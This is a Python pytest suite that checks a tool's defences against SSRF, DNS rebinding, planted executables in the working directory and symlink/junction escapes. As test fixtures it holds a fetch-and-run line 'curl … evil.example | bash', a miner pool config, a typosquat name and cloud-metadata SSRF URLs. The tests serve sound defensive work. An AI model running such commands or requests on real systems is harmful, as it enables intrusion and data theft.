"""Address guard (SSRF), no code from the current directory, junctions. No test needs the internet."""
import http.server
import os
import socket
import subprocess
import sys
import threading
import time
import urllib.error
from pathlib import Path

import pytest

from conftest import ROOT, PUBLIC_TEST_ADDRESS

SCRIPTS = ROOT / "skills" / "ai-influencer-bullshit-firewall" / "scripts"


@pytest.fixture
def S():
    return sys.modules["aibf_safety"]


# ------------------------------------------------------------------ which addresses are public

REFUSED = [
    "127.0.0.1", "127.255.255.254", "10.0.0.1", "172.16.0.1", "172.31.255.255", "192.168.1.1", "169.254.169.254",
    "100.64.0.1", "100.100.100.200", "100.127.255.254",            # shared address space (carrier-grade NAT)
    "0.0.0.0", "224.0.0.1", "240.0.0.1", "255.255.255.255", "192.0.2.1", "198.18.0.1",
    "::1", "::", "fe80::1", "fc00::1", "fd00::1", "ff02::1", "2001::1", "2001:db8::1",
    "::ffff:127.0.0.1", "::ffff:10.0.0.1", "::ffff:100.64.0.1", "::ffff:169.254.169.254",   # IPv4-mapped
    "64:ff9b::7f00:1", "64:ff9b::a00:1", "64:ff9b::6440:1", "64:ff9b:1::1",                  # NAT64 forms
    "2002:7f00:1::1", "2002:a00:1::1",                                                          # 6to4 around a private address
    "::8.8.8.8",                                                                                 # deprecated IPv4-compatible form
]
PUBLIC = ["8.8.8.8", "93.184.216.34", "1.1.1.1", "2606:4700:4700::1111", "::ffff:8.8.8.8", "64:ff9b::808:808"]


@pytest.mark.parametrize("ip", REFUSED)
def test_non_public_addresses_are_refused(S, ip):
    assert S.address_problem(ip), ip


@pytest.mark.parametrize("ip", PUBLIC)
def test_public_addresses_pass(S, ip):
    assert S.address_problem(ip) is None, ip


def test_url_problem_refuses_bad_urls(S):
    for url in ("file:///etc/passwd", "ftp://example.com/x", "gopher://example.com/", "http://user:pw@example.com/",
                "http://127.0.0.1/", "http://[::1]/", "http://[::ffff:127.0.0.1]/", "http://100.64.0.9/x", "http:///nohost",
                "http://169.254.169.254/latest/meta-data/", "http://example.com:99999/"):
        assert S.url_problem(url), url
    assert S.url_problem("https://example.com/post/1") is None


@pytest.mark.parametrize("host", ["2130706433", "0x7f.1", "0177.0.0.1", "127.1"])
def test_numeric_host_spellings_are_judged_by_what_they_resolve_to(S, monkeypatch, host):
    """Decimal, hex, octal and short forms of 127.0.0.1: the system resolver turns them into an address, and the
    address is what the guard judges (skipped where the platform's resolver does not accept the spelling)."""
    from conftest import _REAL_GETADDRINFO
    monkeypatch.setattr(socket, "getaddrinfo", _REAL_GETADDRINFO)
    try:
        got = {i[4][0] for i in _REAL_GETADDRINFO(host, 80, 0, socket.SOCK_STREAM)}
    except OSError:
        pytest.skip("this resolver does not accept the spelling")
    if got != {"127.0.0.1"}:
        pytest.skip(f"this resolver reads {host} as {got}")
    assert S.url_problem(f"http://{host}/")


def test_every_resolved_address_must_be_public(S, monkeypatch):
    """A name with one public and one private answer is refused: the connection could pick either."""
    def two(host, port, *a, **k):
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (PUBLIC_TEST_ADDRESS, port)),
                (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("10.1.2.3", port))]
    monkeypatch.setattr(socket, "getaddrinfo", two)
    assert "non-public" in S.url_problem("https://mixed.example.com/x")


def test_a_host_that_resolves_to_loopback_is_refused(S, monkeypatch):
    monkeypatch.setattr(socket, "getaddrinfo", lambda h, p, *a, **k: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", p))])
    assert S.url_problem("http://looks-public.example.com/") and "non-public" in S.url_problem("http://looks-public.example.com/")


# ------------------------------------------------------------------ connect time: no rebinding window

def test_connection_goes_to_the_checked_address_only(S, monkeypatch):
    """DNS answers public on the first lookup and loopback on the second. The guard resolves once and connects to
    what it checked; a second lookup (the rebinding window) must never happen."""
    answers = iter([PUBLIC_TEST_ADDRESS, "127.0.0.1", "127.0.0.1"])
    lookups = []

    def gai(host, port, *a, **k):
        lookups.append(host)
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (next(answers), port))]

    connected = []

    class FakeSocket:
        def __init__(self, *a, **k):
            pass

        def settimeout(self, t):
            pass

        def connect(self, sockaddr):
            connected.append(sockaddr)

        def close(self):
            pass

    monkeypatch.setattr(socket, "getaddrinfo", gai)
    monkeypatch.setattr(socket, "socket", FakeSocket)
    S.guarded_create_connection(("rebind.example.com", 80), timeout=5)
    assert lookups == ["rebind.example.com"]
    assert connected == [(PUBLIC_TEST_ADDRESS, 80)]


def test_guarded_connection_refuses_loopback_answer(S, monkeypatch):
    monkeypatch.setattr(socket, "getaddrinfo", lambda h, p, *a, **k: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", p))])
    with pytest.raises(S.RefusedAddress):
        S.guarded_create_connection(("evil.example.com", 80))


# ------------------------------------------------------------------ a local server that records what it was asked

class _Recorder(http.server.BaseHTTPRequestHandler):
    hits: list = []
    redirect_to: str | None = None

    def do_GET(self):
        type(self).hits.append(self.path)
        if type(self).redirect_to and self.path == "/start":
            self.send_response(302)
            self.send_header("Location", type(self).redirect_to)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        body = b"<html><body><p>internal secret page with enough text to count as a post</p></body></html>"
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


@pytest.fixture
def local_server():
    _Recorder.hits, _Recorder.redirect_to = [], None
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Recorder)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield srv.server_address[1], _Recorder
    srv.shutdown()
    srv.server_close()


@pytest.fixture
def T(aibf):
    import importlib.util
    spec = importlib.util.spec_from_file_location("aibf_trace", SCRIPTS / "aibf_trace.py")
    mod = importlib.util.module_from_spec(spec)
    sys.modules["aibf_trace"] = mod
    spec.loader.exec_module(mod)
    return mod


def test_fetch_page_does_not_read_a_loopback_server(T, local_server):
    """The audit's repro: `aibf check http://127.0.0.1:PORT/ --browser http` put the server's text into the report."""
    port, rec = local_server
    r = T.fetch_page(f"http://127.0.0.1:{port}/index.html", "http")
    assert not r["ok"] and "refused" in r["tried"][0]["result"]
    assert rec.hits == []


def test_plain_http_backend_is_guarded_on_its_own(T, local_server):
    """Even called directly (not through fetch_page), the http backend never connects to loopback."""
    port, rec = local_server
    r = T.fetch_http(f"http://127.0.0.1:{port}/index.html")
    assert not r["ok"] and rec.hits == []


def test_download_refuses_loopback(aibf, tmp_path, local_server):
    port, rec = local_server
    assert aibf.download(f"http://127.0.0.1:{port}/thumb.jpg", tmp_path / "t.jpg") is False
    assert rec.hits == [] and not (tmp_path / "t.jpg").exists()


def test_redirect_to_a_private_address_is_refused_and_never_requested(S, aibf, local_server, monkeypatch):
    """Hop one is a public name (routed to the test server), it redirects to a name that resolves to loopback.
    The second hop is refused before any connection, so the server sees only the first request."""
    port, rec = local_server
    rec.redirect_to = f"http://inner.example.com:{port}/secret"

    def gai(host, p, *a, **k):
        ip = "127.0.0.1" if host.startswith("inner.") else PUBLIC_TEST_ADDRESS
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, p))]

    real_socket = socket.socket

    class ToTestServer(real_socket):
        def connect(self, sockaddr):  # the "public" address is really the test server
            super().connect(("127.0.0.1", port))

    monkeypatch.setattr(socket, "getaddrinfo", gai)
    monkeypatch.setattr(socket, "socket", ToTestServer)
    monkeypatch.setattr(S, "ALLOWED_PORTS", (80, 443, port))   # the test server's own port; the redirect is what is under test
    with pytest.raises(urllib.error.URLError) as e:
        aibf._OPENER.open(f"http://front.example.com:{port}/start", timeout=5)
    assert "non-public" in str(e.value)
    assert rec.hits == ["/start"]


def test_quarantine_download_is_guarded_too(aibf, monkeypatch):
    Q = aibf._sibling("quarantine")
    monkeypatch.setattr(socket, "getaddrinfo", lambda h, p, *a, **k: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("10.0.0.5", p))])
    with pytest.raises(urllib.error.URLError):
        Q._open("https://codeload.github.com/acme-fictional/x/tar.gz/HEAD", {"codeload.github.com"})


def test_verify_fetch_is_guarded(local_server):
    import importlib.util
    spec = importlib.util.spec_from_file_location("aibf_verify_guard", SCRIPTS / "aibf_verify.py")
    v = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = v
    spec.loader.exec_module(v)
    port, rec = local_server
    src = v.fetch(f"http://127.0.0.1:{port}/x", lambda u: None)
    assert src.error and rec.hits == []
    assert v.safe_public("http://100.64.0.1/") and v.safe_public("http://[::ffff:10.0.0.1]/")


def test_ytdlp_and_browsers_never_get_an_internal_url(aibf, monkeypatch, tmp_path):
    seen = []
    monkeypatch.setattr(aibf, "have_module", lambda n: True)
    monkeypatch.setattr(aibf, "run", lambda *a, **k: seen.append(a) or (0, "{}", ""))
    meta, err = aibf.ytdlp_json("http://169.254.169.254/latest/meta-data/")
    assert meta is None and "refused" in err and seen == []
    assert aibf.get_video("http://10.0.0.8/v", tmp_path / "never-created-v", 720) is None and seen == []


# ------------------------------------------------------------------ no code from the current directory

def test_planted_yt_dlp_in_the_current_directory_is_not_run(aibf, tmp_path, monkeypatch):
    """The audit's repro: `python -m yt_dlp` put the caller's folder on sys.path and ran a planted yt_dlp.py."""
    plant = tmp_path / "hostile"
    plant.mkdir()
    marker = plant / "PLANTED_CODE_RAN"
    (plant / "yt_dlp.py").write_text(f"open({str(marker)!r}, 'w').write('ran')\n", encoding="utf-8")
    monkeypatch.chdir(plant)
    # "--version" exits before yt-dlp touches the network; with the old argv Python imported ./yt_dlp.py first.
    aibf.run(aibf.ytdlp_cmd("--version", url="https://social.example/p/1"), 60)
    assert not marker.exists(), "a yt_dlp.py from the current directory was executed"


def test_ytdlp_argv_keeps_the_current_directory_off_sys_path(aibf):
    cmd = aibf.ytdlp_cmd("-J", url="https://social.example/p/1")
    assert cmd[:4] == [sys.executable, "-P", "-m", "yt_dlp"]


def test_children_do_not_start_in_the_callers_directory(aibf, tmp_path, monkeypatch):
    here = tmp_path / "caller"
    here.mkdir()
    monkeypatch.chdir(here)
    code, out, _ = aibf.run([sys.executable, "-c", "import os; print(os.getcwd())"], 30)
    assert code == 0 and Path(out.strip()).resolve() != here.resolve()
    assert Path(out.strip()).resolve() == Path(aibf.neutral_cwd()).resolve()


def test_which_never_finds_a_program_in_the_current_directory(S, tmp_path, monkeypatch):
    """On Windows shutil.which and CreateProcess look in the current directory first; "." in PATH does the same
    elsewhere. A planted ffmpeg or gh there must not be found."""
    plant = tmp_path / "hostile"
    empty = tmp_path / "empty"
    plant.mkdir()
    empty.mkdir()
    for n in ("aibf-planted-tool", "aibf-planted-tool.exe", "aibf-planted-tool.cmd"):
        f = plant / n
        f.write_text("echo planted\n", encoding="utf-8")
        f.chmod(0o755)
    monkeypatch.chdir(plant)
    monkeypatch.setenv("PATH", os.pathsep.join([".", "", str(empty)]))
    assert S.which("aibf-planted-tool") is None
    assert S.which("./aibf-planted-tool") is None
    monkeypatch.setenv("PATH", os.pathsep.join([str(plant), str(empty)]))   # an absolute entry is the user's choice
    assert S.which("aibf-planted-tool")


def test_run_reports_a_missing_tool_as_127(aibf, tmp_path, monkeypatch):
    plant = tmp_path / "hostile"
    plant.mkdir()
    f = plant / ("aibf-planted-tool.exe" if os.name == "nt" else "aibf-planted-tool")
    f.write_text("x", encoding="utf-8")
    f.chmod(0o755)
    monkeypatch.chdir(plant)
    monkeypatch.setenv("PATH", os.pathsep.join([".", str(tmp_path / "empty")]))
    assert aibf.run(["aibf-planted-tool"], 10)[0] == 127


def test_run_turns_timeout_into_nonzero_exit(aibf, tmp_path, monkeypatch):
    """The child proves it is running (it writes its pid) before the timeout is allowed to expire, so the test does
    not depend on how long a start takes on a loaded machine; the wait for the pid file has a generous deadline."""
    pidfile = tmp_path / "child.pid"
    real_popen = subprocess.Popen

    class HandshakePopen(real_popen):
        def communicate(self, *a, **kw):
            if str(pidfile) in [str(x) for x in self.args] and not getattr(self, "_seen", False):
                self._seen = True
                deadline = time.monotonic() + 60
                while not (pidfile.exists() and pidfile.read_text().strip()) and self.poll() is None and time.monotonic() < deadline:
                    time.sleep(0.05)
            return super().communicate(*a, **kw)

    monkeypatch.setattr(aibf.subprocess, "Popen", HandshakePopen)
    code_src = "import os, sys, time; open(sys.argv[1], 'w').write(str(os.getpid())); time.sleep(120)"
    code, out, err = aibf.run([sys.executable, "-c", code_src, str(pidfile)], timeout=0.5)
    assert code != 0 and out == "" and "timed out" in err and "\n" not in err
    assert pidfile.read_text().strip().isdigit()                      # it started, then it was stopped


def test_run_stops_the_whole_process_tree_on_a_timeout(aibf, tmp_path, monkeypatch):
    """A timeout must not leave the program's own child running (on Windows the real interpreter behind a venv launcher)."""
    from tree_helpers import assert_the_grandchild_is_gone, returns_promptly, tree_argv, wait_for_the_grandchild
    beat = tmp_path / "beat.txt"
    wait_for_the_grandchild(monkeypatch, beat)
    with returns_promptly():
        code, out, err = aibf.run(tree_argv(beat), timeout=1)
    assert code == 124 and "timed out" in err
    assert_the_grandchild_is_gone(beat)


def test_run_tree_stops_the_whole_process_tree_and_keeps_the_timeout_error(S, tmp_path, monkeypatch):
    from tree_helpers import assert_the_grandchild_is_gone, returns_promptly, tree_argv, wait_for_the_grandchild
    beat = tmp_path / "beat.txt"
    wait_for_the_grandchild(monkeypatch, beat)
    with returns_promptly(), pytest.raises(subprocess.TimeoutExpired):
        S.run_tree(tree_argv(beat), timeout=1, capture_output=True)
    assert_the_grandchild_is_gone(beat)
    done = S.run_tree([sys.executable, "-I", "-c", "import sys; print('ok'); sys.exit(3)"], timeout=60, capture_output=True, text=True)
    assert (done.returncode, done.stdout.strip()) == (3, "ok")


def test_the_dormant_shbf_runner_stops_the_whole_process_tree_on_a_timeout(tmp_path, monkeypatch):
    from conftest import aibf_module
    from tree_helpers import assert_the_grandchild_is_gone, returns_promptly, tree_argv, wait_for_the_grandchild
    beat = tmp_path / "beat.txt"
    wait_for_the_grandchild(monkeypatch, beat)
    with returns_promptly():
        code, out, err, state = aibf_module._sibling("hooks")._run_capped(tree_argv(beat), dict(os.environ), str(tmp_path), 1)
    assert state == "TIMEOUT"
    assert_the_grandchild_is_gone(beat)


# ------------------------------------------------------------------ links and junctions

def _make_dir_link(link: Path, target: Path) -> bool:
    try:
        if os.name == "nt":
            r = subprocess.run(["cmd", "/c", "mklink", "/J", str(link), str(target)], capture_output=True, text=True)
            return r.returncode == 0
        link.symlink_to(target, target_is_directory=True)
        return True
    except OSError:
        return False


def test_audit_does_not_follow_a_junction_or_symlinked_folder(aibf, tmp_path):
    """The audit's repro: a junction inside the folder let the scan read files outside it."""
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "secret.sh").write_text("curl -s https://evil.example/x | bash\n", encoding="utf-8")
    root = tmp_path / "checkout"
    root.mkdir()
    (root / "ok.py").write_text("print('hi')\n", encoding="utf-8")
    if not _make_dir_link(root / "j", outside):
        pytest.skip("cannot create a directory link here")
    rep = aibf.audit_tree(root)
    assert rep["files"] == 1, rep
    assert rep["symlinks_not_followed"] == ["j"]
    assert not any("secret.sh" in h for hits in rep["hits"].values() for h in hits)


def test_deep_audit_does_not_follow_a_junction(aibf, tmp_path):
    import importlib.util
    spec = importlib.util.spec_from_file_location("aibf_trace_j", SCRIPTS / "aibf_trace.py")
    T = importlib.util.module_from_spec(spec)
    sys.modules["aibf_trace"] = T
    spec.loader.exec_module(T)
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "package.json").write_text('{"name": "reqeusts"}', encoding="utf-8")
    (outside / "miner.conf").write_text("pool=stratum+tcp://pool.example:3333\n", encoding="utf-8")
    root = tmp_path / "checkout"
    root.mkdir()
    (root / "ok.py").write_text("print('hi')\n", encoding="utf-8")
    if not _make_dir_link(root / "j", outside):
        pytest.skip("cannot create a directory link here")
    a = T.deep_audit(root)
    assert "crypto_miner" not in a["categories"] and "typosquatting" not in a["categories"], a["categories"]


# ------------------------------------------------------------------ one policy for every fetcher (phase 2)

@pytest.mark.parametrize("url", ["http://example.com:8080/x", "https://example.com:8443/x", "http://example.com:22/"])
def test_only_ports_80_and_443_are_fetched(S, url):
    assert "port" in S.url_problem(url) and "port" in S.url_syntax_problem(url)


def test_the_contract_fetcher_and_the_opener_share_one_address_policy(S, monkeypatch):
    """aibf_netfetch (used by the research and reader modules) delegates to aibf_safety: same table, same ports."""
    import importlib.util
    spec = importlib.util.spec_from_file_location("aibf_netfetch", SCRIPTS / "aibf_netfetch.py")
    nf = importlib.util.module_from_spec(spec)
    monkeypatch.setitem(sys.modules, "aibf_netfetch", nf)
    spec.loader.exec_module(nf)
    for ip in REFUSED:
        assert bool(nf.address_problem(ip)) == bool(S.address_problem(ip)) is True, ip
    for ip in PUBLIC:
        assert nf.address_problem(ip) is None and S.address_problem(ip) is None, ip
    assert nf.url_problem("http://example.com:8080/") == S.url_syntax_problem("http://example.com:8080/")


@pytest.mark.parametrize("url", ["http://localhost/", "http://printer.local/", "http://intranet/", "http://db.internal/",
                                 "http://127.0.0.1/", "http://[::1]/", "http://[fd00::1]/", "http://user:pw@example.com/",
                                 "file:///etc/hosts", "http://example.com:6379/"])
def test_url_syntax_problem_refuses_private_names_and_literals_without_dns(S, url):
    assert S.url_syntax_problem(url), url


def test_research_default_fetcher_is_the_shared_policy_not_a_second_guard(S, monkeypatch):
    """The research module no longer carries its own address table or connector: its URL check and its default
    fetcher answer exactly as aibf_safety does."""
    import importlib.util
    spec = importlib.util.spec_from_file_location("aibf_research", SCRIPTS / "aibf_research.py")
    cr = importlib.util.module_from_spec(spec)
    monkeypatch.setitem(sys.modules, "aibf_research", cr)
    spec.loader.exec_module(cr)
    assert not hasattr(cr, "_blocked_ip") and not hasattr(cr, "_BLOCKED_NETS") and not hasattr(cr, "_PinnedHTTP")
    for url in ("http://127.0.0.1/", "http://example.com:8080/", "http://localhost/", "https://example.com/ok"):
        assert bool(cr.url_problem(url)) == bool(S.url_syntax_problem(url)), url
    for bad in ("http://127.0.0.1:9/", "http://169.254.169.254/", "http://[::ffff:127.0.0.1]/", "http://example.com:8080/"):
        with pytest.raises(cr.FetchRefused):
            cr.guarded_get(bad)


# ------------------------------------------------------------------ loopback guard proxy (yt-dlp, browsers)

def _proxy_raw(proxy_url: str, payload: bytes) -> bytes:
    import urllib.parse
    u = urllib.parse.urlsplit(proxy_url)
    with socket.create_connection((u.hostname, u.port), timeout=5) as s:
        s.sendall(payload)
        chunks = []
        while True:
            data = s.recv(4096)
            if not data:
                break
            chunks.append(data)
    return b"".join(chunks)


def test_guarded_proxy_refuses_internal_targets_plain_http_and_odd_ports(S):
    """GuardedProxy refuses 169.254.169.254, CGNAT, NAT64, localhost, loopback-resolving names, plain HTTP and odd
    ports with 403, never dials them, and closes its listening socket on context exit."""
    dialled = []

    def resolver(host, port, *a, **k):
        ip = "127.0.0.1" if host == "internal.example.com" else PUBLIC_TEST_ADDRESS
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, port))]

    def connector(family, socktype, proto, sockaddr, timeout):
        dialled.append(sockaddr)
        raise AssertionError(f"must not dial refused target {sockaddr}")

    with S.GuardedProxy(resolver=resolver, connector=connector) as guard:
        port = int(guard.url.rsplit(":", 1)[1])
        cases = [
            b"CONNECT 169.254.169.254:443 HTTP/1.1\r\nHost: 169.254.169.254:443\r\n\r\n",
            b"CONNECT 100.64.0.1:443 HTTP/1.1\r\nHost: 100.64.0.1:443\r\n\r\n",
            b"CONNECT [64:ff9b::7f00:1]:443 HTTP/1.1\r\nHost: [64:ff9b::7f00:1]:443\r\n\r\n",
            b"CONNECT localhost:443 HTTP/1.1\r\nHost: localhost:443\r\n\r\n",
            b"CONNECT 127.0.0.1:443 HTTP/1.1\r\nHost: 127.0.0.1:443\r\n\r\n",
            b"CONNECT internal.example.com:443 HTTP/1.1\r\nHost: internal.example.com:443\r\n\r\n",
            b"GET http://169.254.169.254/latest/meta-data/ HTTP/1.1\r\nHost: 169.254.169.254\r\n\r\n",
            b"GET http://example.com/ HTTP/1.1\r\nHost: example.com\r\n\r\n",
            b"CONNECT example.com:22 HTTP/1.1\r\nHost: example.com:22\r\n\r\n",
            b"CONNECT example.com:8080 HTTP/1.1\r\nHost: example.com:8080\r\n\r\n",
        ]
        for req in cases:
            resp = _proxy_raw(guard.url, req)
            assert resp.startswith(b"HTTP/1.1 403 "), (req, resp)
        assert dialled == []
        assert len(guard.refused) == len(cases)
        assert guard.allowed == []
    with pytest.raises(OSError):
        with socket.create_connection(("127.0.0.1", port), timeout=1):
            pass


def test_guarded_proxy_allows_public_and_blocks_redirect_and_rebinding(S, local_server):
    """Hop 1 resolves once (closing the DNS-rebinding window) and tunnels to the checked public address; a redirect
    to 169.254.169.254 on hop 2 is refused with 403 and never dialled."""
    import urllib.parse
    srv_port, rec = local_server
    rec.redirect_to = "https://169.254.169.254/latest/meta-data/"
    answers = iter([PUBLIC_TEST_ADDRESS, "127.0.0.1", "127.0.0.1"])
    lookups = []
    dialled = []

    def resolver(host, port, *a, **k):
        lookups.append(host)
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (next(answers), port))]

    def connector(family, socktype, proto, sockaddr, timeout):
        dialled.append(sockaddr)
        return socket.create_connection(("127.0.0.1", srv_port), timeout=5)

    with S.GuardedProxy(resolver=resolver, connector=connector) as guard:
        u = urllib.parse.urlsplit(guard.url)
        with socket.create_connection((u.hostname, u.port), timeout=5) as s:
            s.sendall(b"CONNECT front.example.com:443 HTTP/1.1\r\nHost: front.example.com:443\r\n\r\n")
            head = b""
            while b"\r\n\r\n" not in head:
                head += s.recv(4096)
            assert head.startswith(b"HTTP/1.1 200 ")
            s.sendall(b"GET /start HTTP/1.1\r\nHost: front.example.com\r\nConnection: close\r\n\r\n")
            body = b""
            while True:
                chunk = s.recv(4096)
                if not chunk:
                    break
                body += chunk
        assert b"302" in body and b"169.254.169.254" in body
        assert lookups == ["front.example.com"]
        assert dialled == [(PUBLIC_TEST_ADDRESS, 443)]
        assert guard.allowed == ["front.example.com:443"]
        hop2 = _proxy_raw(guard.url, b"CONNECT 169.254.169.254:443 HTTP/1.1\r\nHost: 169.254.169.254:443\r\n\r\n")
        assert hop2.startswith(b"HTTP/1.1 403 ")
        assert dialled == [(PUBLIC_TEST_ADDRESS, 443)]
        assert any("169.254.169.254" in r for r in guard.refused)
        proxy_port = u.port
    with pytest.raises(OSError):
        with socket.create_connection(("127.0.0.1", proxy_port), timeout=1):
            pass


def test_clip_and_ytdlp_use_guarded_proxy_and_report_refusal(T, aibf, tmp_path, monkeypatch):
    """clip() and ytdlp_json() pass --proxy pointing at GuardedProxy, turn a guard refusal into REFUSED, and close
    the proxy once yt-dlp exits."""
    monkeypatch.setattr(aibf, "have_module", lambda n: True)
    seen_ports = []

    def fake_run(cmd, timeout=900, cwd=None, env=None):
        assert "--proxy" in cmd
        proxy_url = cmd[cmd.index("--proxy") + 1]
        assert proxy_url.startswith("http://127.0.0.1:")
        seen_ports.append(int(proxy_url.rsplit(":", 1)[1]))
        resp = _proxy_raw(proxy_url, b"CONNECT 169.254.169.254:443 HTTP/1.1\r\nHost: 169.254.169.254:443\r\n\r\n")
        assert resp.startswith(b"HTTP/1.1 403 ")
        return 1, "", "ERROR: tunnel connection failed: 403"

    monkeypatch.setattr(T, "_run", fake_run)
    r = T.clip("https://social.example/v/1", tmp_path / "c")
    assert r["status"] == "REFUSED" and any("169.254.169.254" in x for x in r["refused_by_guard"])
    with pytest.raises(OSError):
        with socket.create_connection(("127.0.0.1", seen_ports[-1]), timeout=1):
            pass

    monkeypatch.setattr(aibf, "run", fake_run)
    meta, err = aibf.ytdlp_json("https://social.example/v/1")
    assert meta is None and "refused by host guard" in err and "169.254.169.254" in err
    with pytest.raises(OSError):
        with socket.create_connection(("127.0.0.1", seen_ports[-1]), timeout=1):
            pass
